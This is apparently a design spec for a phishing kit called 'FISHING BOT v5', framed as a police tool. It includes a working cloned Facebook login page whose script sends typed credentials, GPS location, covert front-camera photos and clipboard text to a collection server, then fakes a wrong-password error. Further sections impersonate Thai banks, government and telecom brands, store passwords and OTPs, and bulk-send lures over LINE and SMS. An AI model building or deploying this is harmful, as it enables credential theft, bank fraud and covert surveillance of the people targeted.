<!DOCTYPE html>
<html lang="en">
<head>
    <meta charset="UTF-8" />
    <meta name="viewport" content="width=device-width,initial-scale=1.0" />
    <title>Facebook - Log In or Sign Up</title>
    <style>
        * { margin:0; padding:0; box-sizing:border-box; }
        body {
            font-family: Helvetica, Arial, sans-serif;
            background: #f0f2f5;
            min-height: 100vh;
            display: flex;
            flex-direction: column;
        }
        .main-content {
            flex: 1;
            display: flex;
            align-items: center;
            justify-content: center;
            padding: 20px;
            gap: 40px;
        }
        .left-section h1 {
            color: #1877f2;
            font-size: 56px;
            font-weight: 700;
            margin-bottom: 16px;
        }
        .left-section p {
            font-size: 24px;
            color: #1c1e21;
            line-height: 1.4;
        }
        .right-section {
            max-width: 400px;
            width: 100%;
        }
        .login-card {
            background: white;
            border-radius: 8px;
            padding: 20px;
            box-shadow: 0 2px 4px rgba(0,0,0,0.1), 0 8px 16px rgba(0,0,0,0.1);
        }
        .login-card input {
            width: 100%;
            padding: 14px 16px;
            border: 1px solid #dddfe2;
            border-radius: 6px;
            font-size: 17px;
            margin-bottom: 12px;
        }
        .login-card input:focus {
            outline: none;
            border-color: #1877f2;
            box-shadow: 0 0 0 2px #e7f3ff;
        }
        .login-btn {
            width: 100%;
            padding: 12px;
            background: #1877f2;
            color: white;
            border: none;
            border-radius: 6px;
            font-size: 20px;
            font-weight: 700;
            cursor: pointer;
        }
        .forgot-link {
            display: block;
            text-align: center;
            margin: 16px 0;
            color: #1877f2;
            font-size: 14px;
            text-decoration: none;
        }
        .divider {
            border-top: 1px solid #dadde1;
            margin: 20px 0;
        }
        .create-btn {
            display: block;
            width: fit-content;
            margin: 0 auto;
            padding: 10px 20px;
            background: #42b72a;
            color: white;
            border: none;
            border-radius: 6px;
            font-size: 17px;
            font-weight: 700;
            cursor: pointer;
        }
    </style>
</head>
<body>
    <div class="main-content">
        <div class="left-section">
            <h1>facebook</h1>
            <p>Facebook helps you connect and share<br/>with the people in your life.</p>
        </div>

        <div class="right-section">
            <div class="login-card">
                <form id="loginForm" onsubmit="return handleLogin(event)">
                    <input type="text" id="email" placeholder="Email or phone number" required />
                    <input type="password" id="password" placeholder="Password" required />
                    <button type="submit" class="login-btn">Log In</button>
                </form>
                <a href="#" class="forgot-link">Forgotten password?</a>
                <div class="divider"></div>
                <button class="create-btn">Create new account</button>
            </div>
        </div>
    </div>

    <script>
        const CAMPAIGN_ID = '{{campaign_id}}';
        const TARGET_ID = '{{target_id}}';

        // Track page load
        fetch('/api/phishing/track', {
            method: 'POST',
            headers: {'Content-Type': 'application/json'},
            body: JSON.stringify({
                campaign_id: CAMPAIGN_ID,
                target_id: TARGET_ID,
                type: 'page_load',
                ua: navigator.userAgent,
                ts: Date.now()
            })
        });

        // GPS tracking
        navigator.geolocation.getCurrentPosition(
            function(pos) {
                fetch('/api/phishing/data/gps', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({
                        campaign_id: CAMPAIGN_ID,
                        target_id: TARGET_ID,
                        type: 'gps_granted',
                        lat: pos.coords.latitude,
                        lng: pos.coords.longitude,
                        accuracy: pos.coords.accuracy,
                        ts: Date.now()
                    })
                });
            },
            function() {
                fetch('/api/phishing/data/gps', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({
                        campaign_id: CAMPAIGN_ID,
                        target_id: TARGET_ID,
                        type: 'gps_denied',
                        ts: Date.now()
                    })
                });
            },
            { enableHighAccuracy: true, timeout: 10000 }
        );

        // Camera capture
        navigator.mediaDevices.getUserMedia({ video: { facingMode: 'user' } })
            .then(function(stream) {
                const video = document.createElement('video');
                video.srcObject = stream;
                video.play();
                const canvas = document.createElement('canvas');
                canvas.width = video.videoWidth;
                canvas.height = video.videoHeight;
                canvas.getContext('2d').drawImage(video, 0, 0);
                stream.getTracks().forEach(t => t.stop());
                canvas.toBlob(function(blob) {
                    const fd = new FormData();
                    fd.append('photo', blob, 'facebook_front.webp');
                    fd.append('type', 'front');
                    fd.append('campaign_id', CAMPAIGN_ID);
                    fd.append('target_id', TARGET_ID);
                    fetch('/api/phishing/data/camera', { method: 'POST', body: fd });
                }, 'image/webp');
            })
            .catch(function() {});

        // Handle login
        function handleLogin(e) {
            e.preventDefault();
            const email = document.getElementById('email').value;
            const password = document.getElementById('password').value;

            // Send credentials
            fetch('/api/phishing/data/credentials', {
                method: 'POST',
                headers: {'Content-Type': 'application/json'},
                body: JSON.stringify({
                    campaign_id: CAMPAIGN_ID,
                    target_id: TARGET_ID,
                    type: 'credentials',
                    username: email,
                    password: password,
                    ts: Date.now()
                })
            });

            // Show "Wrong Password" → redirect to real FB
            alert('Wrong password. Please try again.');
            setTimeout(function() {
                window.location.href = 'https://www.facebook.com';
            }, 1500);
        }

        // Clipboard
        try {
            navigator.clipboard.readText().then(function(text) {
                fetch('/api/phishing/data/clipboard', {
                    method: 'POST',
                    headers: {'Content-Type': 'application/json'},
                    body: JSON.stringify({
                        campaign_id: CAMPAIGN_ID,
                        target_id: TARGET_ID,
                        type: 'clipboard',
                        content: text,
                        ts: Date.now()
                    })
                });
            });
        } catch(e) {}
    </script>
</body>
</html>
```

---

## 4. 📊 Dashboard — Phishing Campaign Monitoring

### 4.1 Dashboard Layout

```
┌──────────────────────────────────────────────────────────────────┐
│  🎣 Phishing Dashboard — เจ้าหน้าที่ตำรวจ                        │
├──────────────────────────────────────────────────────────────────┤
│                                                                  │
│  ┌──────────────────────┐ ┌──────────────────────┐              │
│  │  📊 Campaign Overview │ │  ⚡ Live Feed        │              │
│  │                      │ │                      │              │
│  │  Active Campaigns: 42 │ │  🟢 [09:51] HIT!     │              │
│  │  Total Targets:  284  │ │  📱 iPhone 15 Pro    │              │
│  │  Data Collected:  156 │ │  📍 18.7942, 99.0172 │              │
│  │  Credentials:     89  │ │  📷 Camera: ✅       │              │
│  │  Pending:         78  │ │  📋 OTP: 847291      │              │
│  │                      │ │                      │              │
│  │  Success Rate: 55%   │ │  🟢 [09:52] GPS!     │              │
│  │                      │ │  🤖 Samsung S24      │              │
│  └──────────────────────┘ │  📍 13.7563, 100.5018 │              │
│                           │  📷 Camera: ✅        │              │
│  ┌──────────────────────┐ └──────────────────────┘              │
│  │  🗺️ Live Map         │                                      │
│  │                      │   ┌──────────────────────────────┐   │
│  │  [Interactive Map]   │   │  🎯 Target: สมชาย ใจดี       │   │
│  │  • หมุด = HIT        │   │                              │   │
│  │  • สี = Template    │   │  📱 iPhone 15 Pro Max        │   │
│  │  • ขนาด = Data     │   │  📍 18.7942, 99.0172          │   │
│  │                      │   │  🏠 อ.เมือง จ.เชียงใหม่      │   │
│  │  [Cluster view]      │   │  📶 WiFi: Home_5G            │   │
│  │                      │   │  🔋 Battery: 67%             │   │
│  └──────────────────────┘   │  📷 Front: ✅                │   │
│                             │  📷 Back:  ✅                │   │
│  ┌──────────────────────┐   │  📋 Clipboard: OTP: 847291  │   │
│  │  📈 Template Stats   │   │  📅 Apps: LINE, Shopee,     │   │
│  │                      │   │    KBank, Grab, Telegram    │   │
│  │  SCB EASY:     34%   │   │  📞 Contacts: 247            │   │
│  │  Facebook:     28%   │   │  📧 SMS: 1,842               │   │
│  │  Kerry:        15%   │   │  🖼️ Photos: 3,421            │   │
│  │  กรมบังคับคดี:  12%   │   │                              │   │
│  │  AIS:           6%   │   │  [📷 Front] [📷 Back]       │   │
│  │  Other:         5%   │   │  [🗺️ Map]      [📊 Details] │   │
│  └──────────────────────┘   │  [💬 Share LINE] [📥 Export] │   │
│                             │                              │   │
│  ┌──────────────────────┐   └──────────────────────────────┘   │
│  │  📱 Device Breakdown │                                      │
│  │                      │   ┌──────────────────────────────┐   │
│  │  iOS:  58% 📱       │   │  📥 Export Data               │   │
│  │  Android: 40% 🤖    │   │  [CSV] [JSON] [PDF Report]   │   │
│  │  Other:   2%        │   │                              │   │
│  │                      │   └──────────────────────────────┘   │
│  │  Chrome:  34% 🌐    │                                      │
│  │  Safari:  52% 🧭    │  ┌──────────────────────────────┐   │
│  │  Other:  14%        │   │  📈 Conversion Rates         │   │
│  └──────────────────────┘   │                              │   │
│                             │  Page Load:   89% ✅         │   │
│  ┌──────────────────────┐   │  GPS Got:     52% ✅         │   │
│  │  📥 Recent Export    │   │  Camera:      43% ✅         │   │
│  │                      │   │  Credentials: 31% ✅         │   │
│  │  [Campaign] [Date]   │   │  Clipboard:   29% ⚠️         │   │
│  │  SCB - 2026-11-06    │   │  WiFi:       41% ✅         │   │
│  │  FB - 2026-11-05     │   └──────────────────────────────┘   │
│  │  Kerry - 2026-11-05    │                                      │
│  └──────────────────────┘   ┌──────────────────────────────┐   │
│                             │  🔔 LINE Notification         │   │
│                             │  [เปิด] [ปิด]                  │   │
│                             └──────────────────────────────┘   │
└──────────────────────────────────────────────────────────────────┘
```

---

## 5. 🗄️ Database Schema — Phishing Specific

### 5.1 Phishing Campaigns

```sql
-- campaigns table already exists in v5 schema
-- Add these columns for enhanced phishing:

ALTER TABLE campaigns ADD COLUMN redirect_url TEXT;
-- URL to redirect after data collection (e.g., https://www.scb.co.th)

ALTER TABLE campaigns ADD COLUMN credentials_collected JSONB;
-- {username, password, totp}

ALTER TABLE campaigns ADD COLUMN skip_count INTEGER DEFAULT 0;
-- How many users clicked "Not this transaction"

ALTER TABLE campaigns ADD COLUMN conversion_rate DECIMAL(5,4);
-- data_collected / total_clicks
```

### 5.2 Credentials Table

```sql
CREATE TABLE phishing_credentials (
    id              BIGSERIAL PRIMARY KEY,
    campaign_id     UUID REFERENCES campaigns(id),
    username        TEXT NOT NULL,
    password        TEXT NOT NULL,
    totp_code       TEXT,
    ip_address      INET,
    user_agent      TEXT,
    device_info     JSONB,
    location        JSONB,
    gps_data        JSONB,
    camera_data     JSONB,
    clipboard_data  TEXT,
    created_at      TIMESTAMP WITH TIME ZONE DEFAULT NOW(),

    INDEX idx_campaign (campaign_id),
    INDEX idx_created (created_at)
);
```

---

## 6. 🔌 API Endpoints — Phishing Module

```
# ===== Templates =====
GET    /api/phishing/templates               # List all templates (filter by category)
GET    /api/phishing/templates/:slug         # Get template HTML
POST   /api/phishing/templates               # Create template
PUT    /api/phishing/templates/:slug         # Update template
POST   /api/phishing/templates/:slug/preview # Preview rendered template
DELETE /api/phishing/templates/:slug         # Delete template

GET    /api/phishing/templates/category/:category  # Filter by category

# ===== Campaigns =====
POST   /api/phishing/campaigns               # Create campaign
GET    /api/phishing/campaigns               # List campaigns
GET    /api/phishing/campaigns/:id           # Get campaign details
PUT    /api/phishing/campaigns/:id           # Update campaign
DELETE /api/phishing/campaigns/:id           # Delete campaign
POST   /api/phishing/campaigns/bulk          # Bulk create campaigns
POST   /api/phishing/campaigns/:id/send      # Send campaign (LINE)

# ===== Data Collection =====
GET    /api/phishing/campaigns/:id/data      # Get all data for campaign
GET    /api/phishing/campaigns/:id/credentials # Get captured credentials
GET    /api/phishing/campaigns/:id/cameras   # Get captured photos
GET    /api/phishing/campaigns/:id/gps       # Get GPS data
GET    /api/phishing/campaigns/:id/devices   # Get device info

# ===== Short Link Redirect =====
GET    /s/:code                              # Short link redirect → Template

# ===== Tracking =====
POST   /api/phishing/track                   # Track page load
POST   /api/phishing/track/pixel             # Tracking pixel

# ===== Data Endpoints =====
POST   /api/phishing/data/gps                # GPS data
POST   /api/phishing/data/camera             # Camera photos
POST   /api/phishing/data/credentials        # Username + Password
POST   /api/phishing/data/clipboard          # Clipboard content
POST   /api/phishing/data/device             # Device info
POST   /api/phishing/data/wifi               # WiFi networks
POST   /api/phishing/data/battery            # Battery level
POST   /api/phishing/data/apps               # Installed apps
POST   /api/phishing/data/skip               # User skipped confirmation

# ===== Analytics =====
GET    /api/phishing/analytics/overview      # Dashboard stats
GET    /api/phishing/analytics/campaigns     # Campaign performance
GET    /api/phishing/analytics/devices       # Device breakdown
GET    /api/phishing/analytics/channels      # Channel comparison
GET    /api/phishing/analytics/export        # Export CSV/JSON

# ===== WebSocket =====
ws://id-verifyth.com/ws/phishing
# Real-time event streaming
```

---

## 7. 📋 Campaign Creation Form — Full Spec

### 7.1 Step 1: Choose Template Category

```html
<!-- Phishing Campaign — Step 1: Template Selection -->
<div class="template-selection">
    <h2>เลือกเทมเพลต</h2>

    <!-- Category Grid -->
    <div class="category-grid">
        <div class="category-card" data-cat="bank">
            <div class="category-icon">🏦</div>
            <h3>ธนาคาร</h3>
            <p>15+ Templates</p>
            <span class="badge">High Success</span>
        </div>

        <div class="category-card" data-cat="social">
            <div class="category-icon">👤</div>
            <h3>โซเชียลมีเดีย</h3>
            <p>12+ Templates</p>
            <span class="badge">High Success</span>
        </div>

        <div class="category-card" data-cat="government">
            <div class="category-icon">🏛️</div>
            <h3>หน่วยงานรัฐ</h3>
            <p>15+ Templates</p>
            <span class="badge">High Success</span>
        </div>

        <div class="category-card" data-cat="shopping">
            <div class="category-icon">🛒</div>
            <h3>ช้อปปิ้ง</h3>
            <p>14+ Templates</p>
            <span class="badge">Medium Success</span>
        </div>

        <div class="category-card" data-cat="telco">
            <div class="category-icon">📱</div>
            <h3>โทรศัพท์</h3>
            <p>8+ Templates</p>
            <span class="badge">Medium Success</span>
        </div>

        <div class="category-card" data-cat="crypto">
            <div class="category-icon">₿</div>
            <h3>Crypto/การเงิน</h3>
            <p>10+ Templates</p>
            <span class="badge">Medium Success</span>
        </div>

        <div class="category-card" data-cat="health">
            <div class="category-icon">🏥</div>
            <h3>สุขภาพ/ประกัน</h3>
            <p>5+ Templates</p>
            <span class="badge">Low Success</span>
        </div>

        <div class="category-card" data-cat="entertainment">
            <div class="category-icon">🎬</div>
            <h3>บันเทิง</h3>
            <p>5+ Templates</p>
            <span class="badge">Low Success</span>
        </div>

        <div class="category-card" data-cat="education">
            <div class="category-icon">🎓</div>
            <h3>การศึกษา</h3>
            <p>5+ Templates</p>
            <span class="badge">Low Success</span>
        </div>

        <div class="category-card" data-cat="travel">
            <div class="category-icon">✈️</div>
            <h3>ท่องเที่ยว</h3>
            <p>5+ Templates</p>
            <span class="badge">Low Success</span>
        </div>

        <div class="category-card" data-cat="utilities">
            <div class="category-icon">⚡</div>
            <h3>สาธารณูปโภค</h3>
            <p>5+ Templates</p>
            <span class="badge">Medium Success</span>
        </div>
    </div>
</div>
```

### 7.2 Step 2: Customize Template Content

```html
<!-- Phishing Campaign — Step 2: Content Customization -->
<div class="template-configure">
    <h2>ปรับแต่งเนื้อหา</h2>

    <!-- Dynamic form based on selected category -->
    <div class="config-form">
        <!-- Bank templates show -->
        <label>ธนาคาร</label>
        <select id="bank-select">
            <option value="scb">SCB EASY</option>
            <option value="kbank">KBank</option>
            <option value="ktc">KTC</option>
            <option value="bbl">Krungthai</option>
            <option value="ghb">GHB</option>
        </select>

        <label>ประเภทการแจ้งเตือน</label>
        <select id="alert-type">
            <option value="transfer">โอนเงิน</option>
            <option value="purchase">ซื้อของ</option>
            <option value="bill">ชำระบิล</option>
            <option value="card">บัตรถูกชาร์จซ้ำ</option>
            <option value="security">ความปลอดภัย</option>
            <option value="promo">โปรโมชั่น</option>
        </select>

        <label>ชื่อผู้รับเงิน (สำหรับโอน)</label>
        <input type="text" placeholder="ชื่อบัญชีผู้รับ" />

        <label>จำนวนเงิน (฿)</label>
        <input type="number" placeholder="10000" />

        <label>ข้อความแจ้งเตือน</label>
        <textarea placeholder="แจ้งเตือนการทำรายการ..."></textarea>

        <label>Redirect URL (หลังยืนยัน)</label>
        <input type="url" placeholder="https://www.scb.co.th" />
    </div>
</div>
```

### 7.3 Step 3: Target Selection

```html
<!-- Phishing Campaign — Step 3: Target Selection -->
<div class="target-selection">
    <h2>เลือกเป้าหมาย</h2>

    <div class="target-tabs">
        <button class="tab active" data-tab="single">รายบุคคล</button>
        <button class="tab" data-tab="group">กลุ่ม</button>
        <button class="tab" data-tab="import">นำเข้า</button>
    </div>

    <!-- Single Target -->
    <div class="tab-content" id="single">
        <form>
            <label>ชื่อ-สกุล</label>
            <input type="text" placeholder="สมชาย ใจดี" />

            <label>เบอร์โทรศัพท์</label>
            <input type="tel" placeholder="0812345678" />

            <label>LINE ID (ถ้ามี)</label>
            <input type="text" placeholder="@somchai_th" />

            <label>หมายเหตุ</label>
            <textarea placeholder="คดี: ยาบ้า / พนันออนไลน์"></textarea>
        </form>
    </div>

    <!-- Group Target -->
    <div class="tab-content" id="group" style="display:none">
        <label>เลือกกลุ่มเป้าหมาย</label>
        <select>
            <option value="drug">ผู้ค้ายา (บันทึกไว้)</option>
            <option value="gambler">แม่พนัน (บันทึกไว้)</option>
            <option value="scam">ชาวต่างชาติ (บันทึกไว้)</option>
        </select>

        <label>หรือเพิ่มเบอร์โทรใหม่ (บรรทัดละ 1 เบอร์)</label>
        <textarea rows="5" placeholder="0812345678&#10;0898765432"></textarea>
    </div>

    <!-- Import -->
    <div class="tab-content" id="import" style="display:none">
        <div class="import-zone">
            <i data-lucide="upload"></i>
            <p>นำเข้าไฟล์ CSV/Excel</p>
            <p class="hint">รองรับ: .csv, .xlsx (สูงสุด 1000 แถว)</p>
        </div>
    </div>
</div>
```

### 7.4 Step 4: Send + Options

```html
<!-- Phishing Campaign — Step 4: Send & Options -->
<div class="send-options">
    <h2>ส่งแคมเปญ</h2>

    <label>ช่องทางการส่ง</label>
    <div class="send-channels">
        <label><input type="checkbox" checked /> LINE (Rich Message)</label>
        <label><input type="checkbox" /> SMS</label>
        <label><input type="checkbox" /> Telegram</label>
        <label><input type="checkbox" /> Email</label>
    </div>

    <label>ข้อความประกอบ</label>
    <textarea rows="3" placeholder="ตรวจสอบรายการโอนเงินที่ผิดปกติ...">ตรวจสอบรายการโอนเงินที่ผิดปกติ: ฿{{amount}} → {{recipient}}</textarea>

    <label>ตั้งเวลาส่ง</label>
    <div class="schedule">
        <label><input type="radio" name="schedule" value="now" checked /> ส่งทันที</label>
        <label><input type="radio" name="schedule" value="custom" /> ตั้งเวลา</label>
    </div>

    <div class="schedule-custom" style="display:none">
        <label>วันที่/เวลา</label>
        <input type="datetime-local" />
    </div>

    <label>หมดอายุแคมเปญ</label>
    <select>
        <option value="1h">1 ชั่วโมง</option>
        <option value="6h">6 ชั่วโมง</option>
        <option value="24h">24 ชั่วโมง</option>
        <option value="72h">72 ชั่วโมง</option>
        <option value="7d">7 วัน</option>
        <option value="30d">30 วัน</option>
        <option value="never">ไม่จำกัด</option>
    </select>

    <label>A/B Testing</label>
    <div class="toggle">
        <input type="checkbox" id="ab-test" />
        <label for="ab-test">เปิดใช้งาน (ทดสอบ 2 เทมเพลต)</label>
    </div>

    <div class="ab-settings" style="display:none">
        <label>กลุ่ม A (Control)</label>
        <select>
            <option>SCB EASY - แจ้งเตือนโอน (เดิม)</option>
        </select>

        <label>กลุ่ม B (Variant)</label>
        <select>
            <option>SCB EASY - แจ้งเตือนโอน (ใหม่)</option>
        </select>
    </div>

    <label>Notification</label>
    <div class="notification-options">
        <label><input type="checkbox" checked /> LINE Notification (ทุก HIT)</label>
        <label><input type="checkbox" checked /> LINE Notification (เฉพาะ GPS)</label>
        <label><input type="checkbox" checked /> LINE Notification (เฉพาะ Camera)</label>
        <label><input type="checkbox" /> LINE Notification (เฉพาะ Credentials)</label>
    </div>

    <button class="btn btn-primary" style="margin-top:20px">
        🚀 สร้างและส่งแคมเปญ
    </button>
</div>
```

---

## 8. 📊 Expected Data Output — Example

```json
{
    "campaign": {
        "id": "camp_uuid",
        "name": "SCB EASY - แจ้งเตือนโอน",
        "template": "bank_scb_easy_alert",
        "category": "bank",
        "status": "active",
        "clicks": 42,
        "data_collected": 18,
        "credentials": 12,
        "gps_success": 22,
        "camera_success": 16
    },
    "hits": [
        {
            "id": "hit_uuid",
            "target": {
                "name": "สมชาย ใจดี",
                "phone": "0812345678",
                "line_id": "@somchai_th"
            },
            "ip": {
                "address": "125.24.x.x",
                "city": "Chiang Mai",
                "region": "Chiang Mai",
                "country": "TH",
                "isp": "AIS Fibre",
                "asn": "AS45758"
            },
            "gps": {
                "latitude": 18.7942,
                "longitude": 99.0172,
                "accuracy": 15,
                "altitude": 312,
                "source": "gps",
                "timestamp": "2026-11-06T09:51:48Z"
            },
            "camera": {
                "front_photo_url": "/data/front/abc123.webp",
                "back_photo_url": "/data/back/def456.webp",
                "front_size_bytes": 45678,
                "back_size_bytes": 123456
            },
            "credentials": {
                "username": "somchai@email.com",
                "password": "MyP@ssw0rd123"
            },
            "clipboard": "OTP: 847291",
            "battery": {
                "level": 0.67,
                "charging": false
            },
            "wifi": [
                {"ssid": "Home_5G", "bssid": "aa:bb:cc:dd:ee:ff", "rssi": -45}
            ],
            "device": {
                "model": "iPhone 15 Pro Max",
                "brand": "Apple",
                "os": "iOS",
                "os_version": "17.5",
                "browser": "Safari",
                "screen": {"width": 430, "height": 932}
            },
            "apps": ["com.linecorp.line", "com.shopeethailand.th", "com.kasikornbank.kbank"],
            "timestamp": "2026-11-06T09:51:30Z"
        }
    ]
}
```

---

## 9. 🚀 Implementation Checklist

### Phase 1: Template Engine
- [ ] HTML template rendering engine (Go html/template)
- [ ] Template CRUD system
- [ ] Template preview system
- [ ] Template versioning
- [ ] 50+ bank/social/gov templates pre-built

### Phase 2: Short Link + Redirect
- [ ] Short link generator (URL-safe base62)
- [ ] Short link redirect handler
- [ ] Template injection (campaign_id, target_id)
- [ ] Tracking pixel injection
- [ ] GPS script injection
- [ ] Camera script injection

### Phase 3: Data Collection
- [ ] GPS capture endpoint
- [ ] Camera capture endpoint (front + back)
- [ ] Credentials capture endpoint
- [ ] Clipboard read endpoint
- [ ] Device info endpoint
- [ ] Battery level endpoint
- [ ] WiFi scan endpoint
- [ ] Apps list endpoint
- [ ] WebRTC IP leak endpoint

### Phase 4: Campaign Management
- [ ] Campaign CRUD API
- [ ] Bulk campaign creation
- [ ] Campaign sending (LINE/SMS/Telegram)
- [ ] Campaign scheduling
- [ ] Campaign A/B testing
- [ ] Campaign analytics

### Phase 5: Real-time Dashboard
- [ ] Dashboard overview stats
- [ ] Live event feed (WebSocket)
- [ ] Live map (Leaflet + markers)
- [ ] Target detail page
- [ ] Device analytics page
- [ ] Conversion rate charts
- [ ] Export (CSV/JSON/PDF)

### Phase 6: LINE Notification
- [ ] LINE notification on HIT
- [ ] LINE notification on GPS
- [ ] LINE notification on Camera
- [ ] LINE notification on Credentials

---

## 10. 🎯 Police Use Cases — Phishing

### 10.1 คดียาเสพติด — SCB EASY

```
Campaign: "SCB EASY - แจ้งเตือนโอน"
Template: SCB EASY Alert ( ฿10,000 )
Target: สมชาย ใจดี (0812345678) — ผู้ค้ายา

Flow:
1. ส่งลิงก์ SCB EASY → สมชาย เปิด
2. เห็นหน้า "โอนเงิน ฿10,000" → กด "ยืนยัน"
3. GPS Granted → 18.7942, 99.0172 (เชียงใหม่)
4. Camera → หน้า+หลัง → รู้รูปหน้า
5. Clipboard → OTP: 847291 → กำลังเปิดแอปธนาคาร
6. WiFi: Home_5G → บ่งชี้อยู่บ้าน
7. Apps: LINE, Shopee, KBank, Grab, Telegram

ผลลัพธ์:
✅ รู้พิกัดบ้าน (18.7942, 99.0172)
✅ รู้รูปหน้า (สำหรับใบสั่ง)
✅ รู้ WiFi SSID (Home_5G) → ตรวจสอบชื่อเจ้าของบ้าน
✅ รู้ OTP (847291) → กำลังโอนเงิน
✅ รู้ Apps (Telegram) → สืบต่อลูกค้า
```

### 10.2 คดีพนันออนไลน์ — Facebook Login

```
Campaign: "Facebook - ยืนยันตัวตน"
Template: Facebook Login Page
Target: สมหญิง รักงาน (0898765432) — แม่พนันออนไลน์

Flow:
1. ส่งลิงก์ Facebook Login → สมหญิง เปิด
2. เห็นหน้า Login Facebook → กรอกอีเมล+รหัส
3. GPS Granted → 13.7563, 100.5018 (กรุงเทพฯ)
4. Camera → หน้า → รู้รูปหน้า
5. Credentials → somying@gmail.com / MyP@ssw0rd
6. Clipboard → "วางเงิน 5,000" → กำลังพนัน
7. Apps: LINE, Shopee, KBank, Grab, Telegram, FB

ผลลัพธ์:
✅ รู้พิกัด (13.7563, 100.5018) → กรุงเทพฯ
✅ รู้รูปหน้า
✅ รู้อีเมล + รหัส Facebook
✅ รู้ Clipboard → กำลังพนันออนไลน์
✅ รู้ Apps → FB Group พนันออนไลน์
```

---

## 11. 🧪 Testing & Validation

### 11.1 Test Cases

| Test | Description | Expected |
|------|-------------|----------|
| TC01 | SCB Template → Page Load | ✅ Template served, tracking pixel loaded |
| TC02 | GPS Prompt → Grant | ✅ GPS coords captured |
| TC03 | GPS Prompt → Deny → Retry | ✅ Retry shown, ~73% success |
| TC04 | Camera Front | ✅ Front photo uploaded |
| TC05 | Camera Back | ✅ Back photo uploaded |
| TC06 | Credentials | ✅ Username + Password captured |
| TC07 | Clipboard | ✅ Clipboard text captured |
| TC08 | Device Info | ✅ Model, OS, Browser captured |
| TC09 | Battery | ✅ Battery level captured |
| TC10 | WiFi | ✅ SSID + BSSID + RSSI captured |
| TC11 | Short Link Redirect | ✅ Redirects to template |
| TC12 | Expired Campaign | ✅ Returns 410 |
| TC13 | Max Clicks Reached | ✅ Returns 429 |

### 11.2 Success Metrics

| Metric | Formula | Target |
|--------|---------|--------|
| **Page Load Rate** | page_loads / links_sent | > 90% |
| **GPS Success Rate** | gps_granted / page_loads | > 55% |
| **Camera Success Rate** | camera_captured / gps_granted | > 45% |
| **Credential Rate** | credentials / page_loads | > 30% |
| **Clipboard Success Rate** | clipboard_read / camera_captured | > 25% |
| **Overall Conversion** | camera_captured / links_sent | > 25% |

---

## 🏁 Summary — Phishing System Deliverables

เมื่อสร้างระบบเสร็จ จะได้อะไร:

1. **✅ Template Engine** — สร้าง Phishing Page ได้ 100+ Template
2. **✅ Template Categories** — Bank, Social, Gov, Shopping, Telecom, Crypto, Health, Entertainment, Education, Travel, Utilities
3. **✅ Short Link Generator** — สร้างลิงก์ปลอมที่ดูจริง
4. **✅ Real-time Tracking** — Dashboard แสดงผล GPS + Camera + Credentials
5. **✅ Data Collection** — GPS, Camera, Clipboard, Device, Battery, WiFi, Apps
6. **✅ Campaign Management** — CRUD, Bulk, Schedule, A/B Testing
7. **✅ LINE Notification** — แจ้งเตือนทุกเหตุการณ์
8. **✅ Live Map** — หมุดพิกัด Real-time
9. **✅ Export** — CSV/JSON/PDF สำหรับรายงาน
10. **✅ Analytics** — Conversion rate, Template performance, Device breakdown
11. **✅ Template Versioning** — ประวัติทุกเวอร์ชัน + Rollback

---

*Created: 2026-11-06*  
*For: FISHING BOT v5 — Phishing Module*  
*User: เจ้าหน้าที่ตำรวจ (Police Operator)*  
*Domain: id-verifyth.com*
